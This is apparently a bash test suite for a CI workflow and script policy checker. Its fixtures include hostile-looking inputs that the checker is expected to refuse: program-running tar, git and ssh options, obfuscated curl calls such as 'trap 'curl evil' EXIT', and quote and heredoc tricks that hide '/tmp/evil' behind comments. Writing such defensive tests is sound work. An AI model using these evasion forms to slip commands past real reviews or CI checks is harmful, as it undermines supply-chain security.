axfix() { local d; d=$(amfix "$1"); edit_spec "$d" 'rows["bin/witnessed.sh"]["arg_extra"]={"apk":"snap"}'; echo "$d"; }
ax() { # ax NAME RUN ok|caught FRAGMENT [noenv]
  local d env='        env:\n          GH_TOKEN: ${{ github.token }}\n'; d=$(axfix "$1"); [ -z "${5:-}" ] || env=''
  printf 'jobs:\n  j:\n    steps:\n      - name: apk\n'"$env"'        run: %s\n' "$2" \
    > "$d/.github/workflows/stage-verify.yml"
  expm "$3" "$d" "$4" "arg_extra: $2"
}
ax t2x_ok 'bash bin/witnessed.sh apk bin/stage-apk.sh snap' ok -
ax t2x_ok2 'bash bin/witnessed.sh build bin/build-apk.sh' ok - noenv
ax t2x_wrong 'bash bin/witnessed.sh apk bin/stage-apk.sh other' caught 'arg_extra'
ax t2x_missing 'bash bin/witnessed.sh apk bin/stage-apk.sh' caught 'arg_extra'
ax t2x_extra 'bash bin/witnessed.sh build bin/build-apk.sh snap' caught 'arg_extra' noenv
ax t2x_two 'bash bin/witnessed.sh apk bin/stage-apk.sh snap more' caught 'arg_extra'
d=$(amfix t2x_s1); edit_spec "$d" 'rows["bin/witnessed.sh"]["arg_extra"]={"bogus":"snap"}'
expm caught "$d" 'arg_extra' "arg_extra: a STEP that is not in arg_map is an error"
d=$(amfix t2x_s2); edit_spec "$d" 'rows["bin/witnessed.sh"]["arg_extra"]={"apk":"a b"}'
expm caught "$d" 'arg_extra' "arg_extra: a value that is not one plain word is an error"
d=$(amfix t2x_s3); edit_spec "$d" 'rows["bin/witnessed.sh"]["arg_extra"]=["apk"]'
expm caught "$d" 'arg_extra' "arg_extra: an arg_extra that is not an object is an error"
# (3) program-running options are refused as options
tr3() { local d; d=$(cfix "$1" "$2" "${4:-[\"tar\"]}"); expm caught "$d" 'program-running option' "round-3 (3): $2 is refused"; }
tr3 t3_a 'tar --to-command=vi -xf a.tar'
tr3 t3_b 'tar -I/bin/sh -cf x y'
tr3 t3_c 'tar -xIf /opt/zz/python3 a'
tr3 t3_d 'tar -cMF /opt/zz/python3'
tr3 t3_e 'tar -M --info-script=x -cf a b'
tr3 t3_f 'tar --new-volume-script=x -cf a b'
tr3 t3_g 'tar --use-compress-program=ash -cf a b'
tr3 t3_h 'tar --checkpoint-action=exec=sh -cf a b'
tr3 t3_i 'tar -F x -cf a b'
tr3 t3_j 'tar --to-comm=vi -xf a'
tr3 t3_k 'tar xIf /opt/zz/python3 a'
tr3 t3_l 'sort --compress-program=ash f' '' '["sort"]'
tr3 t3_m 'install --strip-program=ash a b' '' '["install"]'
tr3 t3_n 'find . -exec x {} +' '' '["find"]'
tr3 t3_o 'rsync -e ssh a b' '' '["rsync"]'
tr3 t3_p 'rsync -avze ssh a b' '' '["rsync"]'
tr3 t3_q 'ssh -o ProxyCommand=x h' '' '["ssh"]'
tr3 t3_r 'git -c core.sshCommand=x fetch' '' '["git"]'
tr3 t3_s 'make x' '' '["make"]'
d=$(cfix t3_ok1 'tar -xzf "$tmp/X.tgz" -C "$tmp" NAME' '["tar"]'); expm ok "$d" - "round-3 (3): control: tar -xzf \"\$tmp/X.tgz\" -C \"\$tmp\" NAME is admitted"
d=$(cfix t3_ok2 'tar -cf x archive/go' '["tar"]'); expm ok "$d" - "round-3 (3): control: tar -cf x archive/go is admitted"
d=$(cfix t3_ok3 'tar --checkpoint=100 -cf x y' '["tar"]'); expm ok "$d" - "round-3 (3): control: tar --checkpoint=100 (no action) is admitted"
d=$(cfix t3_x1 'tar --to-command=vi -xf a.tar' '["tar"]'); edit_spec "$d" "$DEF"'rows["bin/c.sh"]["exceptions"]=[D("tar --to-command=vi -xf a.tar")]'; expm ok "$d" - "round-3 (3): a deny exception with the exact whole command waives the option"
d=$(cfix t3_x2 'tar --to-command=vi -xf a.tar b' '["tar"]'); edit_spec "$d" "$DEF"'rows["bin/c.sh"]["exceptions"]=[D("tar --to-command=vi -xf a.tar")]'; expm caught "$d" 'program-running option' "round-3 (3): the same entry does not waive a changed tail"
# (4) the ambient handoff: unset before any other child runs
d=$(afix u4_file); python3 - "$d" <<'PY'
import json, sys
d = sys.argv[1]; a = json.load(open(d + "/.ambient.json"))
for e in a: e["file"] = ".github/workflows/release.yml"; e["job"] = "j"
json.dump(a, open(d + "/.ambient.json", "w"))
PY
gen "$d"; expm ok "$d" - "round-3 (4): control: ambient entries bound to the right file and job are admitted"
d=$(afix u4_job); python3 - "$d" <<'PY'
import json, sys
d = sys.argv[1]; a = json.load(open(d + "/.ambient.json"))
for e in a: e["file"] = ".github/workflows/release.yml"; e["job"] = "other"
json.dump(a, open(d + "/.ambient.json", "w"))
PY
gen "$d"; expm caught "$d" 'bound to' "round-3 (4): a step in another job than the entry's is refused"
d=$(afix u4_file2); python3 - "$d" <<'PY'
import json, sys
d = sys.argv[1]; a = json.load(open(d + "/.ambient.json"))
for e in a: e["file"] = ".github/workflows/stage-verify.yml"; e["job"] = "j"
json.dump(a, open(d + "/.ambient.json", "w"))
PY
gen "$d"; expm caught "$d" 'release file' "round-3 (4): an entry bound to another file than release.yml (the old stage-verify.yml) is refused"
d=$(afix u4_file3); python3 - "$d" <<'PY'
import json, sys
d = sys.argv[1]; a = json.load(open(d + "/.ambient.json"))
for e in a: e["file"] = "x"
json.dump(a, open(d + "/.ambient.json", "w"))
PY
gen "$d"; expm caught "$d" 'ambient_env' "round-3 (4): a file that is not a stage file path is an error"
# (5) the pinned step is EXACTLY the ratified one
d=$(pfix v5_noname); python3 - "$d" <<'PY'
import sys
p = sys.argv[1] + "/.github/workflows/release.yml"; t = open(p).read().replace("        name: expose digests.json as the stage output\n", ""); open(p, "w").write(t)
PY
expm caught "$d" 'pinned' "round-3 (5): a pinned step without a name is refused (exactly name, id and run)"
d=$(pfx v5_name 'echo "other=$(jq -c . digests.json)" >> "$GITHUB_OUTPUT"'); expm caught "$d" 'pinned_steps' "round-3 (5): another NAME is an entry error"
d=$(pfx v5_file 'echo "digests=$(jq -c . out.json)" >> "$GITHUB_OUTPUT"'); expm caught "$d" 'pinned_steps' "round-3 (5): another FILE is an entry error"
d=$(pfix v5_job); python3 - "$d" <<'PY'
import json, sys
p = sys.argv[1] + "/.pinned.json"; j = json.load(open(p)); j[0]["job"] = "apk"; json.dump(j, open(p, "w"))
PY
gen "$d"; expm caught "$d" 'pinned_steps' "round-3 (5): another job is an entry error"
# (6) backticks
bt() { kc "$1" "$2" 'launches another program' ; }
bt b6_a 'echo `setsid`'
bt b6_b 'x=`setsid`'
bt b6_c 'echo "`stdbuf`"'
bt b6_d 'echo `true; setsid`'
kc b6_e 'echo `openssl s_client`' 'evaluator'
kc b6_f 'cat `/opt/zz/python3`' 'by a path'
kc b6_g 'echo `echo \`setsid\``' 'launches another program'
ko b6_ok 'echo `cp a b`'
# (7) function and coproc bodies
bt f7_a 'function f { setsid x; }'
bt f7_b 'coproc P { setsid x; }'
bt f7_c 'function f() { setsid x; }'
kc f7_d 'function f { bash -c id; }' 'handed' '["bash"]'
bt f7_e 'select x in a; do setsid y; done'
bt f7_f 'f() { setsid x; }'
ko f7_ok 'function f { cp a b; }'
# (8) line handling
kc l8_a 'echo a\ # ; setsid RAN' 'launches another program'
kc l8_b 'echo "x\"  # " ; setsid RAN' 'launches another program'
kc l8_c 'echo a \\\\\nsetsid RAN' 'launches another program'
ko l8_ok 'echo a # a real comment ; setsid x'
ko l8_ok2 'echo a \\\nb'
# (10) more names outside the forbidden class
for nm in JDK_JAVA_OPTIONS MAKEFLAGS GOROOT GOCACHEPROG LESSOPEN OPENSSL_CONF ACTIONS_RUNTIME_TOKEN ACTIONS_ID_TOKEN_REQUEST_URL; do
  d=$(mk "y_$nm"); printf 'jobs:\n  j:\n    steps:\n      - name: a\n        env:\n          %s: x\n        run: bash bin/build-stage.sh apk "$%s"\n' "$nm" "$nm" > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'never allowed' "round-3 (10): the env name $nm is forbidden in a step env"
  d=$(mk "z_$nm"); printf '["DIGESTS","%s"]' "$nm" > "$d/.envnames.json"; gen "$d"; expm caught "$d" 'env_names' "round-3 (10): $nm in env_names is refused"
done
d=$(afix y_ghtoken2); expm ok "$d" - "round-3 (10): control: GH_TOKEN stays allowed"


# ---- PR 1b round 4
# (4) file and job are REQUIRED on every ambient_env entry
d=$(afix g4_a); AMBIENT_RAW=1 gen "$d"; expm caught "$d" 'ambient_env' "round-4 (4): an ambient_env entry without file and job is an entry error"
d=$(afix g4_b); python3 - "$d" <<'PY'
import json, sys
p = sys.argv[1] + "/.ambient.json"; a = json.load(open(p))
for e in a: e["file"] = ".github/workflows/release.yml"
json.dump(a, open(p, "w"))
PY
AMBIENT_RAW=1 gen "$d"; expm caught "$d" 'ambient_env' "round-4 (4): an entry with a file but no job is an entry error"
# (B) handoff_line: ONE exact source line, once, outside comments
hl() { # hl NAME 'stage-apk.sh body' HANDOFF-LINE-JSON ok|caught FRAG
  local d; d=$(afix "$1"); setfile "$d" bin/stage-apk.sh "#!/usr/bin/env bash\nset -euo pipefail\n$2\n"
  python3 - "$d" "$3" <<'PY'
import json, sys
d = sys.argv[1]; a = json.load(open(d + "/.ambient.json"))
for e in a:
    if e["script"] == "bin/stage-apk.sh": e["handoff_line"] = json.loads(sys.argv[2])
json.dump(a, open(d + "/.ambient.json", "w"))
PY
  gen "$d"; echo "$d"; }
d=$(hl h_ok 'python3 bin/read-token.py run\nunset GH_TOKEN' '"unset GH_TOKEN"'); expm ok "$d" - "round-4 (B): the handoff line present once is admitted"
d=$(hl h_miss 'python3 bin/read-token.py run' '"unset GH_TOKEN"'); expm caught "$d" 'handoff_line' "round-4 (B): a required line that is missing is an error"
d=$(hl h_cmt 'python3 bin/read-token.py run\n# unset GH_TOKEN' '"unset GH_TOKEN"'); expm caught "$d" 'handoff_line' "round-4 (B): a required line present only in a comment is an error"
d=$(hl h_cmt2 'python3 bin/read-token.py run\necho a # unset GH_TOKEN' '"unset GH_TOKEN"'); expm caught "$d" 'handoff_line' "round-4 (B): a trailing comment is not the line"
d=$(hl h_twice 'unset GH_TOKEN\npython3 bin/read-token.py run\nunset GH_TOKEN' '"unset GH_TOKEN"'); expm caught "$d" 'handoff_line' "round-4 (B): a required line present twice is an error"
d=$(hl h_num 'unset GH_TOKEN' '5'); expm caught "$d" 'ambient_env' "round-4 (B): a handoff_line that is not a string is an error"
d=$(hl h_nl 'unset GH_TOKEN' '"unset GH_TOKEN\nx"'); expm caught "$d" 'ambient_env' "round-4 (B): a multi-line handoff_line is an error"
d=$(hl h_ctl 'unset GH_TOKEN' '"unset\u0001GH_TOKEN"'); expm caught "$d" 'ambient_env' "round-4 (B): a handoff_line with a control character is an error"
d=$(hl h_blank 'python3 bin/read-token.py run\nunset GH_TOKEN\nunset GH_TOKEN' '""'); expm ok "$d" - "round-4 (B): a blank handoff_line is no requirement"
# (6) the wrapper tuple needs bash
am g6_ok 'bash bin/witnessed.sh apk bin/stage-apk.sh' ok -
am g6_py 'python3 -I bin/witnessed.sh apk bin/stage-apk.sh' caught 'witnessed.sh'
am g6_sh 'sh bin/witnessed.sh apk bin/stage-apk.sh' caught 'witnessed.sh'
am g6_dot './bin/witnessed.sh apk bin/stage-apk.sh' caught 'witnessed.sh'
am g6_x 'bash -x bin/witnessed.sh apk bin/stage-apk.sh' caught 'witnessed.sh'
am g6_env 'env bash bin/witnessed.sh apk bin/stage-apk.sh' caught 'witnessed.sh'
# (7) the pinned step occurs exactly once
ydup() { python3 -c 'import os,sys;p=sys.argv[1]+"/.github/workflows/release.yml";t=open(p).read();open(p,"w").write(t+sys.argv[2].replace("@@",os.environ["DG"]))' "$@"; }
d=$(pfix w7_same); ydup "$d" '      - id: digests
        name: again
        run: @@
'; expm caught "$d" 'pinned' "round-4 (7): the accepted step twice in the same job is an error"
d=$(pfix w7_job); ydup "$d" '  other:
    runs-on: ubuntu-24.04
    steps:
      - id: digests
        name: again
        run: @@
'; expm caught "$d" 'pinned' "round-4 (7): the same step in another job is an error"
d=$(pfix w7_id); ydup "$d" '      - id: other
        name: again
        run: @@
'; expm caught "$d" 'pinned' "round-4 (7): another step with a different id and the same run text is an error"
# (8) Python listed scripts: the alternate-name / versioned class applies to path-like strings
py8() { local d; d=$(mk "$1"); setfile "$d" bin/tool.py "#!/usr/bin/env python3\nimport subprocess\nX = \"$2\"\n"; edit_spec "$d" 'rows["bin/tool.py"]={"path":"bin/tool.py","tools":[],"signs":False,"runs":[]}'; echo "$d"; }
for pth in archive/vi archive/ash /usr/bin/python3.11 x/rbash usr/bin/perl5.38 x/gsed x/nodejs; do d=$(py8 "p8_${pth//\//_}" "$pth"); expm caught "$d" 'by a path' "round-4 (8): the Python string $pth is refused (deny-class last component)"; done
d=$(py8 p8_ok1 "archive/go.tar"); expm ok "$d" - "round-4 (8): control: a data path archive/go.tar is admitted"
d=$(py8 p8_ok2 "dist/data.json"); expm ok "$d" - "round-4 (8): control: dist/data.json is admitted"
# (10) minimal: an absolute path or a substitution as the command word
ABS10="$work/abs10/x"   # an absolute path in this run's own temp dir: never a fixed host path (advisor ruling, finding 5)
kc a10_a "$ABS10 arg" 'run time or absolute'
kc a10_b '$(echo x) arg' 'run time or absolute'
kc a10_c '`echo x` arg' 'run time or absolute'
kc a10_d '/opt/zz/tool' 'run time or absolute'
d=$(cfix a10_x "$ABS10 arg"); edit_spec "$d" 'rows["bin/c.sh"]["exceptions"]=[{"rule":"script-name","text":"'"$ABS10"' arg","why":"x"}]'; expm ok "$d" - "round-4 (10): a script-name exception with the exact whole command waives an absolute-path command"
ko a10_ok 'cp x y'
# (11) more forbidden env names
for nm in PIP_INDEX_URL DOCKER_HOST KUBECONFIG KUBE_X TAR_OPTIONS MAKEFILES EDITOR VISUAL PAGER GH_HOST GH_REPO GH_EDITOR GH_PAGER GH_CONFIG_DIR OPENSSL_X REGISTRY_AUTH_FILE CC CXX CFLAGS LDFLAGS PWD; do
  d=$(mk "e11_$nm"); printf 'jobs:\n  j:\n    steps:\n      - name: a\n        env:\n          %s: x\n        run: bash bin/build-stage.sh apk "$%s"\n' "$nm" "$nm" > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'never allowed' "round-4 (11): the env name $nm is forbidden in a step env"
  d=$(mk "f11_$nm"); printf '["DIGESTS","%s"]' "$nm" > "$d/.envnames.json"; gen "$d"; expm caught "$d" 'env_names' "round-4 (11): $nm in env_names is refused"
done
d=$(mk e11_tz); printf '["DIGESTS","RECORDS","RECORDS_ARM64","TZ"]' > "$d/.envnames.json"; printf 'jobs:\n  j:\n    steps:\n      - name: a\n        env:\n          TZ: UTC\n        run: bash bin/build-stage.sh apk "$TZ"\n' > "$d/.github/workflows/stage-verify.yml"; gen "$d"; expm ok "$d" - "round-4 (11): control: TZ stays allowed"
# (5, reduced) git configuration that loads a program
for form in 'git --config-env=core.sshCommand=X fetch' 'git -c core.editor=x commit' 'git -c core.pager=x log' 'git -c core.fsmonitor=x status' 'git -c core.hooksPath=x commit' 'git -c core.askPass=x fetch' 'git -c credential.helper=!x fetch' 'git -c credential.helper=x fetch' 'git -c diff.external=x diff' 'git -c gpg.program=x commit' 'git -c alias.x=!id x' 'git --config-env=alias.x=Y x' 'git --upload-pack=p fetch' 'git --receive-pack=p push' 'git --exec-path=x status' 'git --exec-path status'; do
  tr3 "r5_$RANDOM" "$form" '' '["git"]'
done
tr3 r5_gmake 'gmake x' '' '["gmake"]'
d=$(cfix r5_ok 'git -c user.name=x status' '["git"]'); expm ok "$d" - "round-4 (5): control: git -c user.name=x status is admitted"


# ---- PR 1b: deny exceptions are LINE-BOUND ({rule, line, count, why}); a carriage return is refused
dl() { # dl NAME 'script lines' 'python list of exceptions (D(line[,count]) builds a deny entry)' ok|caught FRAG [tools-json]
  local d; d=$(cfix "$1" "$2" "${6:-[]}"); edit_spec "$d" "$DEF"'rows["bin/c.sh"]["exceptions"]='"$3"; expm "$4" "$d" "$5" "line-bound $1: $2 with $3"; }
dl lb_a 'git status\ngit push origin main' '[D("git status")]' caught "'git'"
dl lb_b 'git status' '[D("git status")]' ok -
dl lb_c 'git status\ngit status' '[D("git status")]' caught 'count'
dl lb_d 'git status\ngit status' '[D("git status", 2)]' ok -
dl lb_e 'git status' '[D("git status", 2)]' caught 'count'
cat > "$FXDIR/FXD_12" <<'FXEOF'
trap 'curl evil' EXIT\ncu""rl x
FXEOF
FXD_12=$(cat "$FXDIR/FXD_12")
cat > "$FXDIR/FXD_11" <<'FXEOF'
'curl'
FXEOF
FXD_11=$(cat "$FXDIR/FXD_11")
dl lb_f "$FXD_12" '[D("cu\"\"rl x")]' caught "$FXD_11" '["trap"]'
cat > "$FXDIR/FXD_10" <<'FXEOF'
curl"$x" x
FXEOF
FXD_10=$(cat "$FXDIR/FXD_10")
cat > "$FXDIR/FXD_9" <<'FXEOF'
x=1 curl"$e" x
FXEOF
FXD_9=$(cat "$FXDIR/FXD_9")
cat > "$FXDIR/FXD_8" <<'FXEOF'
curl{,} x
FXEOF
FXD_8=$(cat "$FXDIR/FXD_8")
cat > "$FXDIR/FXD_7" <<'FXEOF'
curl`true` x
FXEOF
FXD_7=$(cat "$FXDIR/FXD_7")
cat > "$FXDIR/FXD_6" <<'FXEOF'
'curl'
FXEOF
FXD_6=$(cat "$FXDIR/FXD_6")
for form in "$FXD_10" "$FXD_9" "$FXD_8" "$FXD_7"; do
  dl "lb_q_$RANDOM" "$form\necho ok" '[D("echo ok")]' caught "$FXD_6"
done
cat > "$FXDIR/FXD_5" <<'FXEOF'
curl a
FXEOF
FXD_5=$(cat "$FXDIR/FXD_5")
cat > "$FXDIR/FXD_4" <<'FXEOF'
[D("curl a")]
FXEOF
FXD_4=$(cat "$FXDIR/FXD_4")
dl lb_g "$FXD_5" "$FXD_4" ok - '[]'
dl lb_i 'git status' '[D("git stat")]' caught 'stale'
dl lb_j 'git status' '[dict(D("git status"), line_sha256="0"*64)]' caught 'line-bound'
dl lb_k 'git status' '[{"rule":"deny","text":"git status","why":"x"}]' caught 'line-bound'
dl lb_l 'git status' '[D("git status"), D("git status")]' caught 'twice'
dl lb_m 'git status' '[dict(D("git status"), count="1")]' caught 'count'
dl lb_n 'git status' '[dict(D("git status"), count=0)]' caught 'count'
dl lb_o 'git status' '[dict(D("git status"), count=True)]' caught 'count'
dl lb_p 'git status' '[dict(D("git status"), extra=1)]' caught 'line-bound'
dl lb_r 'git status' '[dict(D("git status"), why=" ")]' caught 'reason'
dl lb_s 'git status' '[D("git status\nx")]' caught 'line'
dl lb_t 'git status' '[D("")]' caught 'line'
dl lb_u 'git status' '[D("git\tstatus")]' caught 'line'
dl lb_v 'git status' '[D("git status")]' caught 'waives nothing' '["git"]'
dl lb_w 'git status' '[D("echo none")]' caught 'stale'
dl lb_x 'echo a \\\n  git status' '[D("echo a \\")]' caught "'git'"
dl lb_y 'git status \\\n  b' '[D("git status \\")]' ok -
dl lb_z 'tar --to-command=vi -xf a.tar\ntar --to-command=vi -xf a.tar b' '[D("tar --to-command=vi -xf a.tar")]' caught 'program-running option' '["tar"]'
dl lb_za 'git -c core.sshCommand=x fetch\ngit -c core.sshCommand=x fetch b' '[D("git -c core.sshCommand=x fetch")]' caught 'program-running option' '["git"]'
dl lb_zb 'tar --to-command=vi -xf a.tar' '[D("tar --to-command=vi -xf a.tar")]' ok - '["tar"]'
dl lb_zc 'git -c core.sshCommand=x fetch' '[D("git -c core.sshCommand=x fetch")]' ok - '["git"]'
d=$(wfix lb_zd); edit_spec "$d" "$DEF"'rows["bin/witnessed.sh"]["exceptions"].append(D("set -euo pipefail"))'; expm caught "$d" 'waives nothing' "line-bound: a deny entry for a line with no deny finding waives nothing (an error)"
# a carriage return anywhere is refused (the files are written as bytes)
crf() { local d; d=$(cfix "$1" 'echo a'); printf '%b' "$2" > "$d/bin/c.sh"; edit_spec "$d" 'rows["bin/c.sh"]["tools"]=[]'; echo "$d"; }
cat > "$FXDIR/FXD_3" <<'FXEOF'
line-bound: echo x\<CR><LF>curl x is refused (bash does not join it)
FXEOF
FXD_3=$(cat "$FXDIR/FXD_3")
d=$(crf cr_a '#!/usr/bin/env bash\nset -euo pipefail\necho x\\\r\ncurl x\n'); expm caught "$d" 'carriage return' "$FXD_3"
d=$(crf cr_b '#!/usr/bin/env bash\necho a\r\n'); expm caught "$d" 'carriage return' "line-bound: any script with a CR is refused"
cat > "$FXDIR/FXD_2" <<'FXEOF'
rows["bin/c.sh"]["exceptions"]=[D("curl a\r")]
FXEOF
FXD_2=$(cat "$FXDIR/FXD_2")
d=$(crf cr_c '#!/usr/bin/env bash\ncurl a\r\n'); edit_spec "$d" "$DEF""$FXD_2"; expm caught "$d" 'carriage return' "line-bound: no waiver applies to a script with a CR"
d=$(crf cr_ok '#!/usr/bin/env bash\necho a\n'); expm ok "$d" - "line-bound: control: the same script without a CR"
# strip_line reads a script as bash does (REQ-CHAIN-001-AC1, REQ-CHAIN-003-AC3; advisor Oct 17, reproduced by a reviewer): a # line inside a quote that is still
# open from an earlier line is part of the quoted word, never a comment, and an ANSI-C quote $'..' ends at the first quote that is not backslash-escaped. The judge
# REFUSES what it cannot read this way (fail closed) and never drops such a line. crr writes the script text raw (no escape processing).
crr() { local d; d=$(cfix "$1" 'echo a'); printf '%s' "$2" > "$d/bin/c.sh"; edit_spec "$d" 'rows["bin/c.sh"]["tools"]=[]'; echo "$d"; }
H=$'#!/usr/bin/env bash\n'
d=$(crr sl_a "${H}x='"$'\n'"# '; /tmp/evil"$'\n'); expm caught "$d" 'still open' "strip_line: a # line inside a single quote open from an earlier line is refused (the reproducer)"
d=$(crr sl_b "${H}x=\""$'\n'"# \"; /tmp/evil"$'\n'); expm caught "$d" 'still open' "strip_line: the same inside a double quote"
d=$(crr sl_c "${H}x=\"a\\\""$'\n'"# \"; /tmp/evil"$'\n'); expm caught "$d" 'still open' "strip_line: an escaped double quote does not close the double quote"
d=$(crr sl_d "${H}echo \$'a\\'b # c'; /tmp/evil"$'\n'); expm caught "$d" 'absolute path' "strip_line: an ANSI-C quote \$'a\\'b # c' is read to its real end, so what follows it is judged"
d=$(crr sl_e "${H}x=\$'"$'\n'"# '; /tmp/evil"$'\n'); expm caught "$d" 'still open' "strip_line: a # line inside an ANSI-C quote open from an earlier line is refused"
d=$(crr sl_f "${H}x='abc"$'\necho ok\n'); expm caught "$d" 'still open' "strip_line: a quote still open at the end of the script is refused"
d=$(crr sl_g "${H}x='a b'"$'\n# note\necho ok\n'); expm ok "$d" - "strip_line: control: a comment line after a closed quote is a comment"
d=$(crr sl_h "${H}x='a\\'"$'\n'"# it's a comment"$'\necho ok\n'); expm ok "$d" - "strip_line: control: a backslash inside single quotes is literal, so the quote closes and the next # line is a comment"
d=$(crr sl_i "${H}x=\$'a\\'b'"$'\necho ok\n'); expm ok "$d" - "strip_line: control: a closed ANSI-C quote with an escaped quote"
d=$(crr sl_j "${H}cat <<EOF"$'\ndon'"'t"$'\n# x\nEOF\n# real comment\necho ok\n'); expm ok "$d" - "strip_line: control: a heredoc body is data, an apostrophe and a # line in it open no quote"
d=$(crr sl_k "${H}cat <<'EOF'"$'\n# x '"'"$' y\nEOF\necho ok\n'); expm ok "$d" - "strip_line: control: a quoted-delimiter heredoc body is data"
d=$(crr sl_l "${H}cat <<-EOF"$'\n\tit'"'s"$'\n\tEOF\n# real comment\necho ok\n'); expm ok "$d" - "strip_line: control: a <<- heredoc ends at its tab-indented delimiter"
d=$(crr sl_m "${H}echo \$((1<<EOF))"$'\nx='"'"$'\n# '"'"$'; /tmp/evil\nEOF\n'); expm caught "$d" 'not resolved' "strip_line: a << inside (( )) is no heredoc: the quote after it is still judged"
d=$(crr sl_n $'#!/usr/bin/env python3\nx = "it'"'"$'s"\n# it'"'"$'s fine\n'"'"$''"'"$''"'"$'doc\n# it'"'"$'s\n'"'"$''"'"$''"'"$'\n'); expm ok "$d" - "strip_line: control: a Python file is not read with the shell quote model (apostrophes in prose and docstrings)"
d=$(crr sl_o "${H}echo '<<EOF'"$'\nx='"'"$'\n# '"'"$'; /tmp/evil\n'); expm caught "$d" 'still open' "strip_line: a << inside a closed single quote starts no heredoc (seat B, PR 436): the open quote after it is still refused"
d=$(crr sl_p "${H}echo \"a <<EOF\""$'\nx='"'"$'\n# '"'"$'; /tmp/evil\n'); expm caught "$d" 'still open' "strip_line: a << inside a closed double quote starts no heredoc"
d=$(crr sl_q "${H}cat <<E\"O\"F"$'\nbody\nEOF\nx='"'"$'\n# '"'"$'; /tmp/evil\n'); expm caught "$d" 'not resolved' "strip_line: a heredoc delimiter quoted in the middle of a word is refused, not guessed"
d=$(crr sl_r "${H}y=a"$'\n'"echo \${y/ #/}; /tmp/evil"$'\n'); expm caught "$d" 'absolute path' "strip_line: a # after a space inside \${..} is no comment"
d=$(crr sl_s "${H}"$'out=x\nif ! grep -q a <<<"$out"; then fail=$((fail+1)); fi\n'); expm ok "$d" - "strip_line: control: a here-string next to \$((..)) on one line is no heredoc and no shift"
d=$(crr sl_t "${H}cat <<\"EOF\""$'\n# it'"'"$'s\nEOF\ncat <<\\EOF\n# it'"'"$'s\nEOF\necho ok\n'); expm ok "$d" - "strip_line: control: a double-quoted and a backslashed delimiter"
d=$(crr sl_u "${H}x=\$((1<<2))"$'\n'); expm caught "$d" 'not resolved' "strip_line: a << inside \$((..)) is refused"
d=$(crr sl_v "${H}cat <<EOF-X"$'\ndata\nEOF-X\nx='"'"$'\n#'"'"$' ; /tmp/evil\n'); expm caught "$d" 'not a plain word' "strip_line: a delimiter the judge reads only in part is refused (seat A, PR 436)"
d=$(crr sl_w "${H}cat <<'E-F'"$'\n'"'"$'\nE-F\nx='"'"$'\n#'"'"$' ; /tmp/evil\n'); expm caught "$d" 'not a plain word' "strip_line: a quoted delimiter that is not a plain word is refused"
d=$(crr sl_x "${H}echo \"\$(: ')\""$'\n#'"'"$')" ; /tmp/evil\n'); expm caught "$d" 'still open' "strip_line: a quote inside \$( ) inside double quotes is read as shell"
d=$(crr sl_y "${H}x=\$[1<<y]"$'\nx='"'"$'\n#'"'"$' ; /tmp/evil\n'); expm caught "$d" 'not resolved' "strip_line: a << inside \$[ ] is refused"
d=$(crr sl_z "${H}echo \"\${x:-'}\""$'\n#'"'"$'}" ; /tmp/evil\n'); expm caught "$d" 'single quote inside' "strip_line: a single quote inside \${ } inside double quotes is refused"
d=$(crr sl_za "${H}cat <<EOF"$'\nx\n'); expm caught "$d" 'heredoc is still open' "strip_line: a heredoc still open at the end of the script is refused"
d=$(crr sl_zb "${H}"$'x=$(cat <<EOF\nit'"'"$'s\nEOF\n)\n'); expm caught "$d" 'closes a multi-line' "strip_line: a heredoc in a multi-line \$( ) closes on its own line: default deny"
d=$(crr sl_zb2 "${H}"$'echo "$(echo "a")" # d\n(cd x; ls) # e\ncase x in a) y;; esac\n'); expm ok "$d" - "strip_line: control: nested double quotes in \\$( ), a subshell and a case arm on single lines"
d=$(crr sl_zc "${H}cat <<EOF#x"$'\nEOF\nit'"'"$'s\nEOF#x\nx='"'"$'\n# '"'"$'; /tmp/evil\n'); expm caught "$d" 'not a plain word' "strip_line: a delimiter followed by # (bash reads the whole word EOF#x) is refused (seat B, PR 436 round 2)"
d=$(crr sl_zd "${H}cat <<EOF.x"$'\nEOF\nit'"'"$'s\nEOF.x\nx='"'"$'\n# '"'"$'; /tmp/evil\n'); expm caught "$d" 'not a plain word' "strip_line: a delimiter followed by a dot is refused"
d=$(crr sl_ze "${H}cat <<EOF >/dev/null; echo a"$'\nit'"'"$'s\nEOF\n# c\ncat <<EOF|cat\nx\nEOF\n'); expm ok "$d" - "strip_line: control: a delimiter followed by a blank, ;, | or > is read whole"
d=$(crr sl_zf "${H}(( z = 1<<true ))"$'\nx='"'"$'\n#'"'"$' ; echo MARK; /tmp/evil\ntrue\n'); expm caught "$d" 'not resolved' "strip_line: a << inside a bare (( )) is refused (seat A, PR 436 round 2)"
d=$(crr sl_zg "${H}x=\"\$(case a in a) echo '"$'\n'"'"$'"\n# x" ;; esac)" ; echo MARK; /tmp/evil\n'); expm caught "$d" 'still open' "strip_line: a case arm's ) inside \$( ) does not end the substitution (seat A, PR 436 round 2)"
d=$(crr sl_zh "${H}echo a\\"$'\n#; echo MARK; /tmp/evil\n'); expm caught "$d" 'absolute path' "strip_line: a # line after a backslash-newline is part of the joined word, never a comment"
d=$(crr sl_zi "${H}echo a \\"$'\n  # a real comment in the joined line\n  b\n'); expm ok "$d" - "strip_line: control: a continuation line that has a blank before # is a comment after the join"
d=$(crr sl_zj "${H}cat <<EOF >/dev/null"$'\n# $(/tmp/evil)\nEOF\n'); expm caught "$d" 'absolute path' "strip_line: an unquoted heredoc body still runs \$( ) after a #, so the body is kept whole (seat B, PR 436 round 3)"
d=$(crr sl_zk "${H}cat <<EOF >/dev/null"$'\nx # `/tmp/evil`\nEOF\n'); expm caught "$d" 'absolute path' "strip_line: the same with backticks"
d=$(crr sl_zl "${H}cat <<'EOF' >/dev/null"$'\n# $(/tmp/evil)\nEOF\necho ok\n'); expm ok "$d" - "strip_line: control: a quoted-delimiter heredoc body is data, \$( ) in it runs nothing"
d=$(crr sl_zm "${H}cat <<EOF"$'\nE\\\nOF\nx='"'"$'\n#'"'"$' ; /tmp/evil\nEOF\n'); expm caught "$d" 'heredoc body line' "strip_line: an unquoted heredoc body line that ends in a backslash is refused (bash joins it, so the delimiter may be another line; seat A, PR 436 round 3)"
d=$(crr sl_zn "${H}cat <<EOF"$'\nx $(echo '"'"$'\n#'"'"$' ; /tmp/evil)\nEOF\n'); expm caught "$d" 'heredoc body line' "strip_line: an unquoted heredoc body line whose \$( ) runs on to the next line is refused"
